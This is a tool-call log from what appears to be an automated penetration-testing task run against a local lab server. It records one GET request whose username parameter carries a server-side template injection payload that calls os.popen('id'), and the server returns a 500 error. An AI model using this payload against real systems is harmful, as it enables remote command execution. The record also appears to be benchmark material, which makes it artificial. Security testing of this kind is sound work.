# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: ssti_config_globals_rce
- **Call ID**: 3Iwv71tlLUHIMl7OUn4g5TSVPET

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: uid=
method: GET
query-params: username={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32828/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32828/)
[info] request packet (274 bytes):
GET /?username=%7B%7Bconfig.__class__.__init__.__globals__%5B%27os%27%5D.popen%28%27id%27%29.read%28%29%7D%7D HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32828 is open
[info] dns: 148ns, connect: 526.635µs, server: 27.372861ms, total: 28.387626ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-168870585.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-2329795601.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Fri, 04 Dec 2026 09:51:14 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
[info] searching keyword pattern: uid=
``````````

## STDERR

(empty)
